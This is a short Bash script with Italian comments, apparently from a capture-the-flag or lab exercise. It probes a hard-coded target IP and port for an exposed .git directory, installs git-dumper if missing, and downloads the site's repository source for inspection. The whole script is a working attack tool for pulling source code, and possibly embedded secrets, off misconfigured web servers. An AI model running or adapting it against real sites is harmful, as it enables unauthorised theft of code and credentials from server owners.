#!/bin/bash
# Rileva ed eventualmente scarica un repository .git esposto sul target
# Uso: ./13_git_dump.sh [url]
TARGET="${1:-http://154.57.164.78:39263}"
OUTDIR="uplinks_src"

echo "[*] Target: ${TARGET}"

# 1) Verifica esposizione .git
echo "[*] Controllo /.git/HEAD ..."
head_code=$(curl -s -o /dev/null -w "%{http_code}" "${TARGET}/.git/HEAD")
echo "    /.git/HEAD -> HTTP ${head_code}"

if [[ "${head_code}" != "200" ]]; then
  echo "[-] .git non sembra esposto (atteso 200). Controllo anche /.git/config ..."
  curl -s -o /dev/null -w "    /.git/config -> HTTP %{http_code}\n" "${TARGET}/.git/config"
  echo "[!] Se entrambi non sono 200, il vettore .git probabilmente non c'e'."
  exit 1
fi

echo "[+] /.git/HEAD trovato! Contenuto:"
curl -s "${TARGET}/.git/HEAD"

# 2) Assicura git-dumper
if ! command -v git-dumper &> /dev/null; then
  echo "[*] git-dumper non trovato, installo con pipx ..."
  if command -v pipx &> /dev/null; then
    pipx install git-dumper
  else
    echo "[-] pipx non presente. Installa con: sudo apt install pipx && pipx ensurepath"
    echo "    Oppure: pip install git-dumper"
    exit 1
  fi
fi

# 3) Dump del repository
echo "[*] Scarico il repository in ./${OUTDIR} ..."
git-dumper "${TARGET}/.git/" "./${OUTDIR}"

echo "[*] Fatto. Esplora il sorgente:"
echo "    cd ${OUTDIR} && git log --oneline && ls -la"
